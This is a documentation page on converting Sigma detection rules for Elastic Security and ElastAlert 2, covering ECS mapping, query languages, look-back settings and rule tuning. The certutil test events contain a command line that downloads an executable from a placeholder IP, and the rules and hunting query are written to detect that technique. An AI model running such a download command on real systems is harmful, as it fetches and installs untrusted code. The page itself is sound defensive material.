---
icon: elastic
title: Elastic
description: The path from Elastic Agent to an alert in Kibana, then Sigma rules converted, shipped and tuned in Elastic Security or ElastAlert 2.
badges: ["windows / process_creation", "windows / security", "look-back", "exceptions", "elastalert"]
---

You can have a Windows process event in Elasticsearch and a Sigma rule that matches the same event in a test, yet see nothing in Kibana's Alerts table. The difference can start as soon as Elastic stores the event. Your integration decides which data stream receives it, and the field names and types in that stream affect how a query compares the values.

Pick an event you expected to find and follow it through the system. Once you know how to find it in the right stream, you can compare the converted queries and check what the scheduled rule did with the result.

> [!TIP] Page summary
> - Detections run in Kibana as scheduled queries. Elastic Defend is the exception and detects on the host.
> - Convert with the `ecs_windows` pipeline, and replace `from *` with your data streams.
> - Use EQL for sequences and string matching, and ES|QL for counts and hunts.
> - Pin pySigma-backend-elasticsearch 2.3.0 or later, as older ES|QL output is case-sensitive.
> - Set the look-back, timestamp override, indices and action [before import](#indices-override-and-actions).
> - When a rule stays quiet, check the eight [alerting requirements](#alerting-setup).

## Elastic architecture

In the diagram, look at what happens between Elastic Agent collecting the event and Elasticsearch storing it. During that short interval the ingest pipeline can rename a field you've used in your rule. Kibana's detection engine later queries Elasticsearch on a schedule, and the alerts it creates go into an alerts index. If your team expects a notification elsewhere, follow the last step through the connector as well.

<Flow title="From a host to an alert" mode="push" :steps="[
  { label: 'Elastic Agent', kind: 'service', sub: 'integration policy', etl: ['extract', 'buffer'], group: 'Host', icon: 'elastic' },
  { label: 'Ingest pipeline', kind: 'service', sub: 'renames to ECS', via: 'bulk API', etl: ['transform'], group: 'Elasticsearch', icon: 'elastic' },
  { label: 'Data stream', kind: 'store', sub: 'logs-windows.*', via: 'writes', etl: ['load'], group: 'Elasticsearch', icon: 'elastic' },
  { label: 'Detection rule', kind: 'service', sub: 'runs every 5 minutes', via: 'queries', accent: true, group: 'Kibana', icon: 'elastic' },
  { label: 'Connector', kind: 'action', sub: 'webhook, Slack, Jira', via: 'alerts' },
]" />

Elastic Defend is the exception and detects on the host itself, where it can also block. Its alerts arrive in `logs-endpoint.alerts-*`, and they reach the Alerts page only when the prebuilt [Endpoint Security rule](https://github.com/elastic/detection-rules/blob/main/rules/integrations/endpoint/elastic_endpoint_security.toml) is enabled to copy them there.

### Elastic vocabulary

Most Elastic terms describe how events are stored, which is where field names and types are settled.

| Term | Meaning |
|---|---|
| Integration | A package for one product, with agent settings, an ingest pipeline and field mappings |
| Data stream | Where one integration's events are stored, such as `logs-windows.sysmon_operational-default` |
| ECS | Elastic Common Schema, the shared field names that integrations map to |
| Mapping | The type of each field, fixed when the event is stored. It decides whether a match is case-sensitive |
| Space | A separate area of Kibana with its own rules and alerts |
| Detection rule | A query, a schedule, a look-back and its actions, stored in Kibana |
| Connector | A saved destination for alerts, such as a webhook, Slack or Jira |

## Getting data in

Each integration writes to its own data streams using Elastic Common Schema (ECS) field names. Check the names in a stored event before deciding which mapping to use, then restrict the rule to the streams where you found those fields.

### ECS fields

For the Windows conversions here, use the `ecs_windows` pipeline, which turns Sigma's Sysmon-style names into [ECS](https://www.elastic.co/docs/reference/ecs). The common process fields map one to one.

| Sigma | ECS |
|---|---|
| `Image` | `process.executable` |
| `CommandLine` | `process.command_line` |
| `OriginalFileName` | `process.pe.original_file_name` |
| `ParentImage` | `process.parent.executable` |
| `EventID` (Security) | `event.code` |

Some Security log fields have no ECS name, so check hand edits that touch them. `LogonType` stays under `winlog.event_data` as the string `"3"`, while the System integration also writes a readable `winlog.logon.type` such as `Network`. Pick one per rule. The number in `event.code` is a string too, so keep the quotes in `event.code=="4625"` or ES|QL rejects the comparison.

### Data streams

Without a source specified in the pipeline, a converted ES|QL query starts with `from *` and can read across the cluster. To narrow the search, use the pipeline below to set the streams for each `process_creation` rule.

```sigma live targets="esql@ecs_windows"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
```
```yaml pipeline
name: Process data streams
priority: 100
allowed_backends:
  - esql
postprocessing:
  - id: process_streams
    type: replace
    pattern: '^from \* metadata'
    replacement: 'from logs-windows.sysmon_operational-*, logs-endpoint.events.process-* metadata'
    rule_conditions:
      - type: logsource
        category: process_creation
```

Add one step per [log source](/docs/coverage/telemetry) category, using the streams your integrations write.

| Integration | Data stream | Sigma log source |
|---|---|---|
| Windows (Sysmon channel) | `logs-windows.sysmon_operational-*` | `windows / process_creation` and other Sysmon categories |
| System (Security channel) | `logs-system.security-*` | `windows / security` |
| Windows (forwarded events) | `logs-windows.forwarded-*` | `windows / security` through Windows Event Forwarding |
| Windows (PowerShell channel) | `logs-windows.powershell_operational-*` | `windows / ps_script` |
| Elastic Defend | `logs-endpoint.events.process-*` | `windows / process_creation` |

> [!WARNING] Overlaps and gaps
> If both Sysmon and Elastic Defend report the same process start, you could get two alerts. Pick one stream per group of hosts. Security events from Windows Event Forwarding go to `logs-windows.forwarded-*`, so a pipeline that names only `logs-system.security-*` misses every forwarded host.

### Custom ingest pipelines

If you change the parsing in the pipeline that ships with an integration, you can lose your changes at the next upgrade. Put them in a separate `@custom` pipeline instead. When the integration finishes parsing a document, it looks for a pipeline named after the dataset with `@custom` on the end and runs it if it exists. You might recognise the idea from Splunk's [props and transforms](/docs/splunk#props-and-transforms). The example below tags domain controllers, so a rule can filter on `labels.tier`.

```json [Hand-written: PUT _ingest/pipeline/logs-system.security@custom]
{
  "processors": [
    {
      "set": {
        "field": "labels.tier",
        "value": "domain-controller",
        "if": "ctx.host?.name != null && ctx.host.name.startsWith('dc-')"
      }
    }
  ]
}
```

A new field also needs a mapping in the component template of the same name. Elastic's [custom pipeline tutorial](https://www.elastic.co/docs/reference/fleet/data-streams-pipeline-tutorial) covers both, and [troubleshooting ingest pipelines](https://www.elastic.co/docs/troubleshoot/elasticsearch/troubleshoot-ingest-pipelines) shows how to add `event.ingested` to data from your own shippers.

## Searching

### Three query languages

A useful way to compare languages is to pick an event that differs from the rule only in case. Sigma's `contains` ignores case, so you'd expect each query to find the uppercase event below. Compare the operators in the three languages and check what changes when the fourth target adds the Elastic Defend pipeline.

```sigma live targets="esql@ecs_windows,eql@ecs_windows,lucene@ecs_windows,esql@ecs_windows+ecs_windows_elastic_defend" focus="7-9"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
```
```json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in lowercase", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in uppercase", "Image": "C:\\WINDOWS\\SYSTEM32\\CERTUTIL.EXE", "CommandLine": "CERTUTIL -URLCACHE -F http://203.0.113.5/a.exe a.exe"}
]
```

| Language | Use it for | Case-insensitive `contains` |
|---|---|---|
| ES\|QL | Stats, hunting, rare values | Yes from backend 2.3.0, which wraps fields in `to_lower` and lowers the value. `re` stays case-sensitive unless you add `\|i`. |
| EQL | Sequences (`sequence by host.id`) | Yes, with `:` and `like~`. |
| Lucene / KQL | Discover, dashboards, simple rules | Depends on the field's mapping. |

Keep an uppercase event in your tests and pin the backend version, so a regression fails the build. The [CI engines job](/docs/detection-as-code/deployment#run-it-in-the-siem) runs that check in a real Elasticsearch. If you edit converted ES|QL by hand, keep the `to_lower` calls and write values in lowercase.

> [!FIELD] SigmaHQ, 2026
> [pySigma-backend-elasticsearch 2.3.0](https://pypi.org/project/pysigma-backend-elasticsearch/2.3.0/), released on 17 December 2026, made ES|QL output case-insensitive. Rules converted with 2.2.1 or earlier still compare raw fields, so reconvert and redeploy them.

### Case sensitivity

The field's mapping decides whether a Lucene or KQL rule ignores case. A `keyword` field compares exact bytes, and so does a `wildcard` field, which Elastic Defend uses for `process.command_line`. The Lucene output above would miss the uppercase event in a real cluster.

On Elastic Defend data, add the `ecs_windows_elastic_defend` [pipeline](/docs/data-quality/field-mapping). It moves `process.executable` and the parent fields to their `.caseless` subfields, where Elasticsearch [lowercases](https://github.com/elastic/elasticsearch/blob/main/docs/reference/elasticsearch/mapping-reference/normalizer.md) both the stored value and the search term.

> [!WARNING] `.caseless` stops at 1,024 characters
> In the [Elastic Defend mapping](https://github.com/elastic/endpoint-package/blob/main/package/endpoint/data_stream/process/fields/fields.yml), `process.command_line.caseless` has `ignore_above: 1024`. A longer command line is stored in the main field only, so a query on `.caseless` doesn't see it. Encoded PowerShell often runs past that length.

## Alerting

Once you can find the event with a query, check whether the scheduled rule has the same access to the data. It also needs to run at a time when that event falls inside its search window.

### Alerting setup

If you're waiting for a notification, check Kibana's Alerts page first. An alert there means the rule has already matched and you can start by checking its action. The eight checks below also help you trace a missing alert back to the rule or the data it reads.

| Requirement | Where it is set | When it is missing |
|---|---|---|
| Detections are [turned on](https://www.elastic.co/docs/solutions/security/detect-and-alert/turn-on-detections) | [Kibana and Elasticsearch settings](#turn-on-detections), then one visit per space | The Alerts page says "Let's set up your detection engine" |
| Integrations collect the logs | The agent policy: System for the Security log, Windows for Sysmon and PowerShell, or Elastic Defend | The data stream doesn't exist, and the rule's last response is **Warning** |
| The rule searches those streams | `index` in the rule, or `FROM` in [ES\|QL](#data-streams) | It succeeds with no alerts, or reads the whole cluster |
| The rule's last editor may read them | That user's [role](https://www.elastic.co/docs/solutions/security/detect-and-alert/detections-privileges), as the rule runs on an API key with a copy of their rights | A warning about read privileges, or no alerts |
| The window is wider than the ingest delay | [Interval, look-back and timestamp override](#interval-and-look-back) | Late events are skipped |
| Data stays hot for a day | The lifecycle policy, with [at least 24 hours](https://www.elastic.co/docs/solutions/security/detect-and-alert/set-rule-data-sources) in the hot tier | Slow or failed runs once data moves to cold or frozen |
| An action is attached | A connector, plus [`actions` in the rule](#indices-override-and-actions) | Alerts wait in Kibana until somebody opens the page |
| Failed runs raise an alarm | The [Rule Monitoring tab](https://www.elastic.co/docs/solutions/security/detect-and-alert/monitor-rule-executions) and the [execution check](/docs/detection-as-code/deployment#rule-executed) | A failed rule looks the same as a quiet one |

> [!WARNING] The last person to save a rule lends it their rights
> On Elastic Stack, saving a rule creates an API key from the editor's current privileges. If someone without access to `logs-endpoint.*` fixes a typo, the rule keeps running and stops matching. Import rules from CI as one service user whose role can read every source stream and use the connectors, and have that user save the rule again after its role changes. Turning a rule off and on [doesn't refresh the key](https://www.elastic.co/docs/troubleshoot/security/detection-rules).

### Turn on detections

A self-managed cluster needs HTTPS between Elasticsearch and Kibana, plus these settings, before it can run a rule. Serverless has detections on from the start. On Elastic Cloud and self-managed stacks, a user with enough rights has to open **Detection rules (SIEM)** once in each Kibana space that will hold rules.

```yaml [kibana.yml]
xpack.encryptedSavedObjects.encryptionKey: '<at least 32 random characters>'
```

```yaml [elasticsearch.yml]
xpack.security.enabled: true
```

Keep the encryption key in your secret store and use the same one on every Kibana node. After changing it, restart every detection rule, as Elastic's setup page asks.

### Rule types

Work out what should trigger the alert before you convert. For example, a query that finds a known string can be useful in two different kinds of rule, depending on whether you want to hear about each match or only the first appearance of a value.

| You want to find | Rule type | Sigma source |
|---|---|---|
| A known value or pattern | Custom query | Any rule, `lucene` target |
| Events in order, or an expected event that does not arrive | EQL | Rules and some correlations, `eql` target |
| Counts or computed values | ES\|QL | Rules and count correlations, `esql` target |
| A burst of volume | Threshold | Hand-built from a correlation |
| A value seen for the first time | New terms | No Sigma equivalent |

> [!TIP] Turn a noisy Sigma rule into a new terms rule
> Convert the rule to `lucene`, paste the query into a new terms rule, and set `new_terms_fields` to `["host.id", "user.name"]` with `history_window_start: now-30d`. A certutil rule that fires daily then alerts only when a user runs it on a host for the first time in 30 days. Keep fields such as `process.command_line` out, or every event looks new.

If the order of events matters, use an EQL sequence. You can describe the activity even when you don't know which strings to look for in advance. The example below follows five failed logons through to a success.

```eql [EQL: failed logons, then a success]
sequence by user.name with maxspan=10m
  [authentication where event.outcome == "failure"] with runs=5
  [authentication where event.outcome == "success"]
```

### Counting failed logons

Each target handles a ten-minute window differently, so check how yours counts before you trust a threshold. This correlation fires at 20 failed remote logons from one address.

```sigma live targets="lucene@ecs_windows,esql@ecs_windows,eql@ecs_windows" focus="7-12"
title: Failed remote logon
id: 5b7c2d91-3e4f-4a6b-8c9d-0e1f2a3b4c5d
name: failed_remote_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType:
      - 3
      - 10
  condition: selection
---
title: Many failed logons from one source
correlation:
  type: event_count
  rules:
    - failed_remote_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    gte: 20
level: medium
```
```json events
[
  {"_expect": true, "_note": "A remote client fails a network logon as alice", "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"},
  {"_expect": true, "_note": "A remote client fails an RDP logon as bob", "EventID": 4625, "LogonType": 10, "TargetUserName": "bob", "IpAddress": "198.51.100.7"},
  {"_expect": false, "_note": "The backup service account fails a service logon", "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"},
  {"_expect": false, "_note": "Carol mistypes her password at the local console", "EventID": 4625, "LogonType": 2, "TargetUserName": "carol", "IpAddress": "127.0.0.1"}
]
```
```json replay
[
  {"note": "One address fails twenty network logons in five minutes", "alert": true, "every": "15s", "events": [
    {"_times": 20, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "A service retries a stale password forty times", "alert": false, "every": "10s", "events": [
    {"_times": 40, "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"}
  ]}
]
```

| Target | Output | Catch |
|---|---|---|
| `lucene` | Query DSL with a `terms` aggregation and `bucket_selector` | A `_search` body for the Elasticsearch API |
| `esql` | Fixed ten-minute buckets with `date_trunc` | 12 failures at 10:08 and 8 at 10:11 do not reach 20 |
| `eql` | `sequence by source.ip` with `runs=20` | EQL [limits](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/eql/eql-syntax.md) `runs` to 100 |

### Interval and look-back

A late search and a late event need different settings. A rule that **runs every** 5 minutes with 1 minute of **additional look-back time** searches the last 6 minutes. The overlap gives the rule time to start late without producing duplicate alerts.

Now suppose an agent comes back online after 20 minutes. Its events still carry an old `@timestamp` outside that window. To pick them up, override the timestamp with `event.ingested` (see [late events](/docs/time#late-events)).

| Situation | What goes wrong | Fix |
|---|---|---|
| Rule runs 3 minutes late | Events in the gap are skipped | Look-back at least as long as typical delays |
| Agent offline for 20 minutes | Events arrive with old timestamps | Timestamp override on `event.ingested` |
| Kibana down for an hour | Every rule has a gap | [Fill rule gaps](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/fill-rule-gaps.md) manually or automatically |
| Aggregating ES\|QL with long look-back | Overlap is counted twice | Keep look-back short, or suppress by the `BY` fields |

Widen the converter's defaults, which are 1 minute of look-back and no override. In [elastic/detection-rules](https://github.com/elastic/detection-rules/tree/main/rules/windows), 484 of the 505 Windows rules search `now-9m` on a 5 minute interval, and 444 use `event.ingested`. Backend options set the first, and the [next section](#indices-override-and-actions) adds the second.

```bash
sigma convert -t esql -p ecs_windows -f siem_rule_ndjson \
  -O schedule_interval=5 -O loopback_time=4 rules/ > rules.ndjson
```

Raise **Max alerts per run** (`max_signals`, default 100) for the few rules that should fire fleet-wide, such as ransomware precursors. A rule matching thousands of hosts otherwise stops at 100. The Kibana setting `xpack.alerting.rules.run.alerts.max` caps it, and so does an ES|QL query's `LIMIT`.

## Shipping Sigma rules

A change you make to a rule in Kibana might work perfectly until the next time someone merges an unrelated change and the build imports the whole collection again. The import overwrites your edit. Keep those changes in the build by converting to `siem_rule_ndjson`, finishing the file with `jq` and importing it from CI.

### Indices, override and actions

Before importing the file, check which events the rule will search and where an alert will go. The converter supplies default index patterns for Lucene and EQL, leaves the timestamp override unset in every format and writes `"actions": []` for every rule.

Create the connector in Kibana first. The filter below takes its ID and fills in those settings for a file of `process_creation` rules.

```jq [Hand-written: finish.jq]
.timestamp_override = "event.ingested"
| if has("index") then .index = $streams else . end
| .actions = [{
    id: $connector, action_type_id: ".webhook", group: "default",
    params: {body: "{\"rule\": \"{{context.rule.name}}\", \"alerts\": {{state.signals_count}}}"},
    frequency: {summary: true, notifyWhen: "onActiveAlert", throttle: null}
  }]
```

```bash
jq -c --arg connector "$CONNECTOR_ID" \
  --argjson streams '["logs-windows.sysmon_operational-*", "logs-endpoint.events.process-*"]' \
  -f finish.jq rules.ndjson > rules.ready.ndjson
```

With `summary: true` the webhook gets one message per run that found something. Use `summary: false` for one per alert. Keep actions in this file, as an import that overwrites a rule [replaces its actions](https://www.elastic.co/docs/solutions/security/detect-and-alert/manage-detection-rules) with the ones it contains. Actions also need a [paid tier](#elastalert-or-elastic-security).

### Import from CI

One request loads the file, and `overwrite=true` replaces rules that share a `rule_id`, so CI can run it on every merge. It comes from Kibana's own [import script](https://github.com/elastic/kibana/blob/main/x-pack/solutions/security/plugins/security_solution/server/lib/detection_engine/scripts/import_rules.sh).

```bash
curl -u "$KIBANA_USER:$KIBANA_PASSWORD" -H 'kbn-xsrf: true' -H 'elastic-api-version: 2023-10-31' \
  -X POST "$KIBANA_URL/api/detection_engine/rules/_import?overwrite=true" \
  --form file=@rules.ready.ndjson
```

### Converted rule fixes

Review converted rules for four habits that Elastic follows in its [prebuilt rules](https://github.com/elastic/detection-rules).

| Habit | Reason |
|---|---|
| Keep `_id` in ES\|QL rules | Elastic deduplicates alerts by `_id`. `KEEP` or `DROP` without it can alert twice. Stack 9.4 adds `METADATA _id` at run time, while 9.3 and earlier need it in your `FROM`. `STATS ... BY` queries can't be deduplicated this way |
| Use `:`, `in~`, `like~` and `regex~` in hand-written EQL | They ignore case |
| List spellings in KQL, as in `process.name:(CMD.EXE or Cmd.exe or cmd.exe)` | Keyword fields compare with case |
| Use triple-quoted strings for paths in ES\|QL `LIKE` | Backslash escapes both the pattern and the string literal |

## Tuning and hunting

### Exceptions or Sigma filters

Suppose an analyst has added an exception for a deployment agent during an overnight rollout. If the team wants to keep it after the rollout, put it through the same review as any other change to the rule. You can keep lasting exclusions in Sigma [filters](/docs/filtering), and treat Elastic [exceptions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md) as temporary. Once a week, look through the exceptions analysts added during triage and move the ones you still need into Git.

| | Elastic exception | Sigma filter |
|---|---|---|
| Stored in | Kibana | Git, next to the rules |
| Case | Case-sensitive | Ignores case, like any Sigma value |
| Wildcards | `matches` operator, on `keyword`, `text` or `wildcard` fields | `endswith`, `contains` and other modifiers |
| Visible in the query | No | Yes, as a `NOT (...)` clause |

Exceptions behave differently in EQL and ES|QL rules. In EQL, one is checked against every event in a sequence, so excluding one step disables the whole sequence for that value. In ES|QL, it can't refer to a field created with `EVAL`.

Whichever one you use, match a full path. An exception on `process.parent.name` or a filter on `ParentImage|endswith: '\deploy-agent.exe'` also hides an attacker's copy in `C:\Users\Public`.

> [!TIP] Exclude by signer with a nested condition
> On Elastic Defend data, `process.Ext.code_signature` is an array, and Elastic lists it among the fields that need **Add nested condition**. As two flat conditions, `subject_name` and `trusted: true` can match different entries, so a file with your vendor's name on an untrusted signature next to another trusted one is excluded.

### Alert suppression

If you still want to know when a script runs, an exception could hide the very event you want to investigate. A script that runs every minute on one host could give you 1,440 alerts a day. You'd probably investigate the first one. [Suppression](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/alert-suppression.md) keeps one alert with a count per group of up to five fields (three before 9.2). Group process rules by `host.name` and `user.name`. The free Basic licence has no suppression. If you use a narrow Sigma filter instead, bear in mind that you lose even the first alert for the activity you exclude.

### Building block rules

Sometimes you need a record of an event because it helps you interpret another alert, even though you wouldn't ask an analyst to investigate that event on its own. For those events you can use [building block rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/about-building-block-rules.md), whose alerts the Alerts table hides by default. They still count towards entity risk scores, and another rule can search them in `.alerts-security.alerts-*`. The converter doesn't set the flag, so this command adds it to every `low` rule before import, `informational` ones included, as both become `low` severity.

```bash
jq -c 'if .severity == "low" then . + {building_block_type: "default"} else . end' \
  rules.ready.ndjson > rules.bb.ndjson
```

Keep the downstream rule in Sigma too, as a [correlation](/docs/correlation#chaining-weak-signals) over the base rules, so the logic that combines the signals is reviewed alongside them.

### Hunting with ES|QL

In Discover's ES|QL mode, count how many hosts show the same behaviour. The hand-written query below looks back two weeks for unusual parents of `certutil.exe`. Start with the rare parents when you investigate, then check what accounts for the common ones before you decide to exclude them.

```esql [ES|QL: rare certutil parents (hand-written)]
from logs-endpoint.events.process-*, logs-windows.sysmon_operational-*
| where @timestamp > now() - 14 days
  and event.action in ("start", "Process creation")
  and to_lower(process.name) == "certutil.exe"
| stats runs = count(*), hosts = count_distinct(host.id) by process.parent.executable
| where hosts <= 2
| sort runs asc
```

Elastic's own [hunts](https://github.com/elastic/detection-rules/tree/main/hunting) mostly use this shape. When one finds a pattern you want an alert for, write it as a Sigma rule, so it gets test events, a filter file and every backend.

## ElastAlert or Elastic Security

Run detections in Elastic Security on Elastic's own stack. It has more than 1,000 prebuilt rules, a triage queue and gap monitoring, and it runs EQL sequences and ES|QL `STATS`, which ElastAlert doesn't. Prebuilt rules work on the free Basic licence, but [rule actions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/common-rule-settings.md) to Slack, Jira or PagerDuty, suppression and machine learning rules need a paid tier.

Add [ElastAlert 2](https://github.com/jertel/elastalert2) for the cases below. It is an Apache 2.0 Python service that queries the cluster on a schedule and sends matches to more than 40 [alerters](https://github.com/jertel/elastalert2/blob/master/docs/source/alerts.rst). The original Yelp ElastAlert is [archived](https://github.com/YelpArchive/elastalert).

| Case | Setup |
|---|---|
| Elastic's free tier | A notifier that reads `.alerts-security.alerts-*`, as in CISA's [Logging Made Easy](https://github.com/cisagov/lme-docs/blob/main/docs/integrations/elastalert.md) |
| OpenSearch, or a platform with ElastAlert built in, such as [Security Onion](https://github.com/Security-Onion-Solutions/securityonion-docs/blob/master/elastalert.rst) | The rule engine, with rules generated from Sigma so you can move again |
| `flatline` and `spike` rules | The rule engine for those rules only |

### Scaling ElastAlert

If you find that a single ElastAlert process can't finish its searches on time, you might be tempted to run another copy with the same configuration. Its maintainers describe each instance as [independent of the others](https://github.com/jertel/elastalert2/discussions/938), so two replicas with the same rules [send every alert twice](https://github.com/jertel/elastalert2/discussions/451).

Leave the Helm chart's `replicaCount` at 1 and raise [`max_threads`](https://github.com/jertel/elastalert2/blob/master/docs/source/configuration.rst) from its default of 10 first. When one process can't keep up, split the rules between instances and give each its own `writeback_index`, as an instance also resends any unsent alert it finds in that index for a rule it knows. An Elasticsearch 8 upgrade [means recreating](https://github.com/jertel/elastalert2/blob/master/docs/source/recipes/faq.rst) those indices.

### Converting for ElastAlert

The `elastalert` target ships in [pySigma-backend-elasticsearch](https://github.com/SigmaHQ/pySigma-backend-elasticsearch) and writes one ElastAlert rule per Sigma rule. `ecs_windows` isn't marked for it, so `sigma-cli` needs `--disable-pipeline-check`, and the mapping still works because the ElastAlert backend builds on the Lucene one.

```bash
sigma convert -t elastalert -p ecs_windows --disable-pipeline-check rules/certutil_download.yml
```

```yaml [sigma-cli output]
description: Certutil used to download a file with -urlcache.
filter:
- query:
    query_string:
      query: "(process.executable:*\\\\certutil.exe OR process.pe.original_file_name:CertUtil.exe)
        AND process.command_line:(*\\-urlcache* OR *\\/urlcache* OR *\u2013urlcache*
        OR *\u2014urlcache* OR *\u2015urlcache*)"
index: '*'
name: Certutil download
priority: 3
type: any
```

Add three settings in a deployment step before you load it: `alert`, which ElastAlert 2 [requires](https://github.com/jertel/elastalert2/blob/master/docs/source/ruletypes.rst), a real `index` list, and `query_key` with `realert` for per-host suppression. The `query_string` has the Lucene [case problem](#case-sensitivity), so `*\-urlcache*` misses `-URLCACHE`.

Count correlations over one base rule convert too. The failed logon rule becomes a native `frequency` rule with `num_events: 20` and `query_key: source.ip`. The backend refuses `temporal` correlations, multi-rule correlations, and `lt` or `lte` conditions.

## Deployment layouts

The layout decides whether rules keep running when a node or a Kibana instance fails. Elastic publishes one [reference architecture](https://www.elastic.co/docs/deploy-manage/reference-architectures) that suits security data, and a set of [ingest architectures](https://www.elastic.co/docs/manage-data/ingest/ingest-reference-architectures) to feed it.

| Published layout | Choose it when |
|---|---|
| [Hot/frozen cluster](https://www.elastic.co/docs/deploy-manage/reference-architectures/hotfrozen-high-availability) across three availability zones | You keep months of logs. Rules search the hot tier, which has replicas |
| Elastic Agent straight to Elasticsearch | Hosts can reach the cluster. Start here |
| Elastic Agent to [Logstash](https://www.elastic.co/docs/manage-data/ingest/ingest-reference-architectures/agent-ls) to Elasticsearch | You need a disk queue, extra enrichment or a second destination |
| Elastic Agent to [Kafka](https://www.elastic.co/docs/manage-data/ingest/ingest-reference-architectures/agent-kafka-es) to Elasticsearch | Your company already runs Kafka as its message bus |

### Layouts to avoid

Adding another instance works differently for each service. When two Kibana instances share the rule queue you can restart one without interrupting the other, whereas two ElastAlert instances with the same rules will each send their own alert for every match. The table compares the risks in each layout.

| Layout | Effect on detections | Replacement |
|---|---|---|
| One Elasticsearch node | A failure stops every rule and can lose data. Elastic [advises against it](https://www.elastic.co/docs/deploy-manage/production-guidance/availability-and-resilience/resilience-in-small-clusters) in production | Two data nodes and a tiebreaker, the smallest layout Elastic calls suitable |
| Two Elasticsearch nodes | The cluster survives the loss of one particular node only | Add the tiebreaker node |
| One Kibana instance | Rules run inside Kibana, so they stop whenever it restarts | A second instance, which [shares the rule queue](https://www.elastic.co/docs/deploy-manage/production-guidance/kibana-task-manager-scaling-considerations) and raises capacity |
| Several ElastAlert replicas with the same rules | Every match alerts once per replica | [One instance per set of rules](#elastalert-or-elastic-security) |

### Elastic on Kubernetes

[Elastic Cloud on Kubernetes](https://www.elastic.co/docs/deploy-manage/deploy/cloud-on-k8s) (ECK) is Elastic's operator for Elasticsearch, Kibana, Elastic Agent and Logstash. It handles rolling upgrades and TLS certificates, and it [generates the encryption keys](https://www.elastic.co/docs/deploy-manage/deploy/cloud-on-k8s/k8s-kibana-advanced-configuration) that Kibana instances have to share. Back up that secret, because the API keys stored with your rules can't be read without it. ECK comes in a Basic and an Enterprise tier.

## References

- [Elastic: Reference architectures](https://www.elastic.co/docs/deploy-manage/reference-architectures)
- [Elastic: Resilience in small clusters](https://www.elastic.co/docs/deploy-manage/production-guidance/availability-and-resilience/resilience-in-small-clusters)
- [Elastic Cloud on Kubernetes](https://www.elastic.co/docs/deploy-manage/deploy/cloud-on-k8s)
- [Elastic: Turn on detections](https://www.elastic.co/docs/solutions/security/detect-and-alert/turn-on-detections)
- [Elastic: Detections privileges](https://www.elastic.co/docs/solutions/security/detect-and-alert/detections-privileges)
- [Elastic: Set rule data sources](https://www.elastic.co/docs/solutions/security/detect-and-alert/set-rule-data-sources)
- [Elastic: Monitor rule executions](https://www.elastic.co/docs/solutions/security/detect-and-alert/monitor-rule-executions)
- [Elastic: Troubleshoot detection rules](https://www.elastic.co/docs/troubleshoot/security/detection-rules)
- [Elastic: Customize data with ingest pipelines](https://www.elastic.co/docs/reference/fleet/data-streams-pipeline-tutorial)
- [Kibana: import_rules.sh example](https://github.com/elastic/kibana/blob/main/x-pack/solutions/security/plugins/security_solution/server/lib/detection_engine/scripts/import_rules.sh)
- [ES|QL: LIKE](https://www.elastic.co/docs/reference/query-languages/esql/functions-operators/operators#esql-like)
- [EQL syntax](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/eql/eql-syntax.md)
- [Elastic Common Schema](https://www.elastic.co/docs/reference/ecs)
- [Elastic Agent: Windows integration](https://www.elastic.co/docs/reference/integrations/windows)
- [Elastic Agent: System integration](https://www.elastic.co/docs/reference/integrations/system)
- [Data stream naming scheme](https://www.elastic.co/docs/reference/fleet/data-streams)
- [Elastic: Choose the right rule type](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/choose-the-right-rule-type.md)
- [Elastic: Common rule settings](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/common-rule-settings.md)
- [Elastic: Fill rule execution gaps](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/fill-rule-gaps.md)
- [Elastic: ES|QL rules and alert deduplication](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/esql.md)
- [Elastic: Add and manage exceptions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md)
- [Elastic: Create and manage value lists](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/create-manage-value-lists.md)
- [Elastic: Alert suppression](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/alert-suppression.md)
- [Elastic: About building block rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/about-building-block-rules.md)
- [Elastic: New terms rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/new-terms.md)
- [Elastic: Timeline](https://github.com/elastic/docs-content/blob/main/solutions/security/investigate/timeline.md)
- [Elasticsearch: ES|QL operators](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/esql/functions-operators/operators.md)
- [Elasticsearch: normalizer](https://github.com/elastic/elasticsearch/blob/main/docs/reference/elasticsearch/mapping-reference/normalizer.md)
- [Elastic Defend process field mappings](https://github.com/elastic/endpoint-package/blob/main/package/endpoint/data_stream/process/fields/fields.yml)
- [elastic/detection-rules](https://github.com/elastic/detection-rules)
- [elastic/detection-rules: hunting](https://github.com/elastic/detection-rules/tree/main/hunting)
